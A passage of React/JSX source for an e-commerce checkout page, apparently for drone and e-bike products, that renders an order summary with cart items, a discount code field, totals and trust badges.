            {/* Mobile Toggle */}
            <div className="lg:hidden mb-4">
              <button
                onClick={() => setShowOrderSummary(!showOrderSummary)}
                className="w-full flex items-center justify-between bg-white p-4 rounded-lg shadow-sm border border-gray-200"
              >
                <span className="font-semibold text-gray-900">
                  Show order summary {showOrderSummary ? '' : `($${total.toFixed(2)})`}
                </span>
                {showOrderSummary ? <ChevronUp size={20} /> : <ChevronDown size={20} />}
              </button>
            </div>

            {/* Order Summary */}
            <div className={`bg-white rounded-xl shadow-sm border border-gray-200 ${
              showOrderSummary || window.innerWidth >= 1024 ? 'block' : 'hidden lg:block'
            }`}>
              <div className="p-6 space-y-6">
                <h3 className="text-lg font-semibold text-gray-900">Order Summary</h3>
                
                {/* Cart Items */}
                <div className="space-y-4">
                  {cartItems.length === 0 ? (
                    <div className="text-center py-8">
                      <p className="text-gray-500 mb-4">Your cart is empty</p>
                      <Link 
                        to="/drone-ebike" 
                        className="text-blue-600 hover:text-blue-700 font-medium"
                      >
                        Continue Shopping
                      </Link>
                    </div>
                  ) : (
                    cartItems.map((item) => (
                      <div key={item.id} className="flex items-center space-x-4">
                        <button
                          onClick={() => handleRemoveItem(item.id)}
                          className="text-gray-400 hover:text-red-500 transition-colors"
                        >
                          <X size={16} />
                        </button>
                        <div className="relative">
                          <img
                            src={item.image}
                            alt={item.name}
                            className="w-16 h-16 object-cover rounded-lg"
                          />
                          <div className="absolute -top-2 -right-2 bg-gray-500 text-white text-xs rounded-full w-5 h-5 flex items-center justify-center">
                            {item.quantity}
                          </div>
                        </div>
                        <div className="flex-1 min-w-0">
                          <h4 className="text-sm font-medium text-gray-900 truncate">{item.name}</h4>
                          {item.variant && <p className="text-sm text-gray-500">{item.variant}</p>}
                        </div>
                        <div className="text-right">
                          <div className="text-sm font-medium text-gray-900">${(item.price * item.quantity).toFixed(2)}</div>
                          <div className="text-xs text-gray-500">${item.price} each</div>
                        </div>
                      </div>
                    ))
                  )}
                </div>

                <hr className="border-gray-200" />

                {/* Promo Code */}
                <div className="space-y-3">
                  <div className="flex space-x-2">
                    <input
                      type="text"
                      placeholder="Gift card or discount code"
                      className="flex-1 px-3 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent text-sm"
                    />
                    <button className="px-4 py-2 bg-gray-100 text-gray-700 rounded-lg hover:bg-gray-200 transition-colors text-sm font-medium">
                      Apply
                    </button>
                  </div>
                </div>

                <hr className="border-gray-200" />

                {/* Totals */}
                <div className="space-y-3">
                  <div className="flex justify-between text-sm">
                    <span className="text-gray-600">Subtotal</span>
                    <span className="text-gray-900">${subtotal.toFixed(2)}</span>
                  </div>
                  <div className="flex justify-between text-sm">
                    <span className="text-gray-600">Shipping</span>
                    <span className="text-gray-900">
                      {shipping === 0 ? 'Free' : `$${shipping.toFixed(2)}`}
                    </span>
                  </div>
                  <hr className="border-gray-200" />
                  <div className="flex justify-between text-lg font-semibold">
                    <span className="text-gray-900">Total</span>
                    <span className="text-gray-900">${total.toFixed(2)}</span>
                  </div>
                </div>

                {/* Trust Badges */}
                <div className="bg-gray-50 p-4 rounded-lg">
                  <div className="flex items-center justify-between text-sm text-gray-600">
                    <div className="flex items-center space-x-2">
                      <Lock size={16} />
                      <span>Secure checkout</span>
                    </div>
                    <div className="flex items-center space-x-2">
                      <Truck size={16} />
                      <span>Free shipping over $50</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
};

export default CheckoutPage;